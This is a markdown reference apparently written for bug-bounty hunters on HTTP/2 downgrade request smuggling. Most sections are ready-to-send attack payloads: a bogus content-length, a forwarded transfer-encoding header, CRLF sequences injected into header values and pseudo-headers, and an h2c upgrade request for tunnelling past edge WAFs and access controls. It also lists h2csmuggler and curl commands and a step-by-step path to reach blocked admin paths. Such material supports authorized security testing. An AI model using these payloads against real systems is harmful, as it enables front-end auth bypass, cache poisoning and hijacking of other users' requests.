# HTTP/2 Smuggling — Deep Reference (H2.CL / H2.TE / h2c / h2 CRLF)

> Modern edges speak HTTP/2 to the client and **downgrade to HTTP/1.1** to the origin. Smuggling hides in
> that rewrite. This is the under-hunted gold seam — everyone assumes "HTTP/2 = safe." (Basecamp #1211724, $7,500.)

---

## 0. WHY HTTP/2 DOWNGRADE SMUGGLES

HTTP/2 is **binary and length-framed** — each message has an explicit, unambiguous length (DATA frame
lengths). So *native* h2→h2 has no CL/TE ambiguity. The bug appears when the edge **translates h2 into an
HTTP/1.1 byte stream** for the back-end:

```
client --HTTP/2 frames--> [ EDGE: rewrites to HTTP/1.1 text ] --HTTP/1.1--> [ ORIGIN ]
                                   ^ if it trusts your h2 content-length, or doesn't strip CR/LF,
                                     or forwards transfer-encoding → the rewritten h1 stream desyncs the origin
```

Three primitives: **H2.CL** (lie in `content-length`), **H2.TE** (smuggle `transfer-encoding`), **h2 CRLF**
(inject `\r\n` into header names/values that the edge concatenates verbatim).

---

## 1. H2.CL — bogus content-length over HTTP/2

HTTP/2 ignores `content-length` for framing (it has DATA-frame lengths), but a buggy edge may **copy your
content-length into the downgraded HTTP/1 request**. Send a request whose declared CL is *smaller* than the
real body — the surplus body bytes become a smuggled request to the origin.

Logical h2 request (Burp shows pseudo-headers `:method`/`:path`/`:authority`):
```
:method   POST
:path     /
:authority TARGET
content-length: 0

GET /smuggle-test-h2cl HTTP/1.1
Host: TARGET
Foo: x
```
After downgrade the origin sees an HTTP/1 request with `Content-Length: 0` — so it treats the body
(`GET /smuggle-test-h2cl ...`) as the **next** request. **Detect** with timing (set CL larger than body → origin
hangs) just like §1 in desync-detection.md, then **confirm self-paired** with a unique marker path.

---

## 2. H2.TE — smuggle transfer-encoding through the downgrade

HTTP/2 has **no chunked encoding** — a spec-compliant edge must reject/strip a `transfer-encoding` header.
A buggy edge **forwards** it. After downgrade the origin sees `Transfer-Encoding: chunked` and chunk-parses,
while the edge framed the message by h2 length → desync.
```
:method   POST
:path     /
:authority TARGET
transfer-encoding: chunked

0

GET /smuggle-test-h2te HTTP/1.1
Host: TARGET
Foo: x
```
Cycle the same obfuscations as TE.TE (`transfer-encoding:\tchunked`, ` transfer-encoding: chunked`, etc.) —
edge h2-header validation often differs from h1.

---

## 3. h2 CRLF INJECTION — \r\n inside header names/values

In HTTP/2, `\r\n` (0x0d 0x0a) is just **data** inside a header field — it carries no framing meaning. If the
edge builds the downgraded HTTP/1 request by naive string concatenation (`name + ": " + value + "\r\n"`),
embedding `\r\n` in a **value** (or name) injects brand-new HTTP/1 headers — or a whole request line.

Inject a transfer-encoding via a header value (Basecamp-class):
```
h2 header  ->  name: foo   value: bar\r\nTransfer-Encoding: chunked
downgrades to HTTP/1:
  foo: bar
  Transfer-Encoding: chunked      <-- now a real header at the origin → H2.TE desync
```
Inject an entire smuggled request:
```
h2 header value:  bar\r\n\r\nGET /smuggle-test-h2crlf HTTP/1.1\r\nHost: TARGET\r\nX: x
downgrades to a header line followed by a full second request line in the h1 stream → desync
```
Also abuse the **pseudo-headers**:
```
:path      /x HTTP/1.1\r\nHost: evil\r\n\r\nGET /  (smuggle via :path)
:authority TARGET\r\nX-Injected: 1                 (host-header injection / cache-key poisoning)
:method    GET /smuggled HTTP/1.1\r\nFoo: x
```
**Detect**: send the injected header, watch whether the *origin's* behavior changes (extra header echoed,
new 404 marker, desync delay) — not just an edge `400`. A pure edge rejection is not a finding.

---

## 4. h2c UPGRADE SMUGGLING (cleartext HTTP/2 tunneling)

If a front-end proxy honors `Upgrade: h2c` but the back-end mishandles it, you can tunnel a raw HTTP/2
connection *past* the proxy's request inspection — effectively smuggling arbitrary requests (and bypassing
edge ACL/WAF) to the back-end.
```
GET / HTTP/1.1
Host: TARGET
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: <base64 SETTINGS frame>

<after 101 Switching Protocols, speak HTTP/2 frames directly to the back-end>
```
Tool: **h2csmuggler** (`h2csmuggler.py -x https://TARGET --test`, then `--upgrade` to send smuggled paths).
Detect: a `101 Switching Protocols` from a proxied host that *shouldn't* expose h2c upstream → probe internal/
admin paths the edge normally blocks (front-end auth bypass).

---

## 5. FRAME-LEVEL NOTES (for crafting / debugging)

```
HEADERS frame  → carries the (HPACK-compressed) pseudo + regular headers. Pseudo (:method/:path/
                 :authority/:scheme) MUST precede regular headers. Injecting framing chars here is the
                 h2 CRLF vector.
DATA frame(s)  → the body. Total DATA length = the *true* message length. content-length is advisory;
                 a mismatch between content-length and summed DATA length is itself an anomaly some edges
                 mishandle (send content-length != actual DATA bytes to probe).
END_STREAM     → flag that ends the request. If the edge maps END_STREAM to "request complete" but copies a
                 contradictory content-length downstream → H2.CL.
```
Practical: **use Burp** — it speaks HTTP/2 natively, lets you set pseudo-headers, add header names/values
containing `\r\n` (enable "Allow HTTP/2 ... with newlines"), and disable header normalization. `nghttp`/
`curl --http2-prior-knowledge` also send raw frames for scripted probes.

---

## 6. DETECTION QUICK PATH

```
1. Confirm edge speaks h2:   curl -sI --http2 https://TARGET -w '%{http_version}\n'
2. Assume origin is h1 (downgrade). 
3. H2.CL: send h2 POST, content-length=0, real body = smuggled req → timing + self-paired marker.
4. H2.TE: send h2 POST with transfer-encoding: chunked → timing + marker.
5. h2 CRLF: put \r\nTransfer-Encoding: chunked (then full \r\n\r\nGET /marker) in a header value.
6. h2c: Upgrade: h2c → 101? → h2csmuggler to reach edge-blocked paths.
7. Confirm every hit on YOUR OWN second request; narrate cross-user impact.
```

---

## 7. REAL-REPORT CALLOUTS

- **Basecamp (1211724, $7,500)** — HTTP request smuggling via HTTP/2 (downgrade). The reference example that
  HTTP/2-fronted apps are *not* immune; the h1 origin is the soft target.
- **Cloudflare Transform Rules (1478633, $6,000)** & **Origin Rules host_header newlines (1575912, $3,100)** —
  CDN *config* layer injecting newlines/escape sequences into forwarded requests: an edge-side analog of h2
  CRLF where the proxy itself builds a malformed upstream request.
- **Apache Tomcat CSD (2327341, CVE-2024-21733)** — client-side desync that pairs naturally with h2-fronted
  setups where the browser pools connections.
